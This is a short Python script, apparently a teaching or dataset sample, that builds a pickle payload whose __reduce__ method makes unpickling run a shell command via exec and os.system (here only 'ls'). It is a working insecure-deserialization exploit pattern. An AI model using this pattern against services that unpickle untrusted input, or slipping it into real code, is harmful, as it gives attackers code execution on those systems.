import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)


def makePayload():
    '''
    Create a payload object and return it
    '''
    return Payload()


def main():
    '''
    Main function
    '''
    payload = makePayload()
    data = makePickleData(payload)
    print(data)


if __name__ == '__main__':
    main()